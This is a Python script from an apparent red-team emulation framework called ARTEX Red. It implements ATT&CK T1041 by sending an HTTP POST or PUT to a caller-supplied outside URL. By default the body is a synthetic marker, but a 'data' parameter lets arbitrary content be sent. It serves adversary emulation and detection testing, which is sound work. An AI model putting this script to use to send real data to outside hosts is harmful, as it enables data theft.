# Author: Suhail Akhtar — Enhancement: ARTEX Red execution layer (technique script).
"""T1041 Exfiltration Over C2 Channel (HTTP POST of a synthetic payload)."""
import os
import re
import uuid
from urllib.parse import urlparse
import netprobe as np

target = os.environ.get("RED_TARGET", "").strip()
p = np.params()
url = (p.get("url") or "").strip()
marker = re.sub(r"[^A-Za-z0-9_.-]", "-", np.marker(p))[:64]
method = (p.get("method") or "POST").upper()
if method not in ("POST", "PUT"):
    method = "POST"
payload = p.get("data") or ("ARTEX-RED-EXFIL marker=%s nonce=%s action=%s" % (
    marker, uuid.uuid4().hex[:12], np.action_id() or "local"))
if not url:
    np.emit({"target": target, "ok": False, "error": "url is required"}, code=2)
u = urlparse(url)
if u.scheme not in ("http", "https") or not u.hostname:
    np.emit({"target": target, "ok": False, "error": "url must be an absolute http(s) URL"}, code=2)
port = u.port or (443 if u.scheme == "https" else 80)
path = u.path or "/"
if u.query:
    path += "?" + u.query
body = payload.encode("utf-8")
res = np.http_request(u.hostname, port, method=method, path=path, body=body, timeout=10.0,
                      tls=(u.scheme == "https"), host_header=u.hostname,
                      headers={"Content-Type": "text/plain", "User-Agent": "ARTEX-Red Exfil",
                               "X-ArtEx-Exfil": marker})
ok = bool(res.get("status")) and "error" not in res
print("T1041 target=%s url_host=%s status=%s bytes=%d" % (target, u.hostname, res.get("status"), len(body)))
np.emit({"target": target, "url_host": u.hostname, "port": port, "method": method,
         "ok": ok, "status": res.get("status", 0), "bytes_sent": len(body),
         "ms": res.get("ms"), "response_preview": (res.get("body") or "")[:200],
         "error": res.get("error", "")})
